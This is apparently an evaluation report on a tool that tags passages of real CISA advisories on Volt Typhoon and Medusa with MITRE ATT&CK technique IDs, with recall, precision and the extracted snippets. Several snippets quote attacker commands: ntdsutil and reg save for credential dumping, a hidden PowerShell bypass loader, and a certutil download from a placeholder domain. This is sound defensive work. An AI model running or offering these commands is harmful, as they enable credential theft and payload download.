# Extractor on real CISA advisory PDFs, 2026-12-12

Recall 15/15 = 1.0. Precision 29/29 = 1.0. False positives: 0.

| Report | Hits | Missed | Acceptable found | False positives |
|---|---|---|---|---|
| aa23-144a_volt_typhoon_lotl.pdf | T1003.002 T1033 T1047 T1059.001 T1090 T1489 T1560.001 | - | T1082 | - |
| aa24-038a_volt_typhoon_ci.pdf | T1047 T1059.001 | - | T1003.001 T1033 T1059 T1082 T1090 T1105 T1112 T1113 T1218 T1560.001 | - |
| aa25-071a_medusa.pdf | T1047 T1059.001 T1082 T1105 T1112 T1490 | - | T1003.001 T1489 T1529 | - |

## What the extractor found

### aa23-144a_volt_typhoon_lotl.pdf

- T1003.002 (program): `reg save hklm\system sy.dat Additional commands The actor executed the following additional commands:`
- T1033 (attack_id): ``
- T1047 (program): `wmic process call create "cmd.exe /c mkdir C:\windows\Temp\McAfee_Logs & ntdsutil \"ac i ntds\" ifm \"create full C:\Windows\Temp\McAfee_Logs\"`
- T1059.001 (attack_id): ``
- T1082 (attack_id): ``
- T1090 (program): `netsh interface portproxy add v4tov4 listenport=50100 listenaddress=0.0.0.0 connectport=1433 connectaddress=<rfc1918 internal ip address>" where <rfc1918 intern`
- T1489 (program): `net stop \`
- T1560.001 (program): `rar.exe a –{REDACTED} c:\Windows\temp\{REDACTED} D:\{REDACTED}\`

### aa24-038a_volt_typhoon_ci.pdf

- T1003.001 (attack_id): ``
- T1033 (attack_id): ``
- T1047 (program): `wmic process get name,processid   WMI command lists all running processes with`
- T1059 (attack_id): ``
- T1059.001 (attack_id): ``
- T1082 (attack_id): ``
- T1090 (attack_id): ``
- T1105 (attack_id): ``
- T1112 (attack_id): ``
- T1113 (attack_id): ``
- T1218 (attack_id): ``
- T1560.001 (attack_id): ``

### aa25-071a_medusa.pdf

- T1003.001 (attack_id): ``
- T1047 (attack_id): ``
- T1059.001 (program): `powershell -nop -w hidden -noni -ep bypass &([scriptblock]::create((  New-Object System.IO.StreamReader(  New-Object System.IO.Compression.GzipStream((  New-`
- T1082 (attack_id): ``
- T1105 (program): `certutil -f urlcache https://<domain>/<remotefile>.css <localfile>.dll`
- T1112 (program): `reg add HKLM\System\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t`
- T1489 (attack_id): ``
- T1490 (attack_id): ``
- T1529 (attack_id): ``

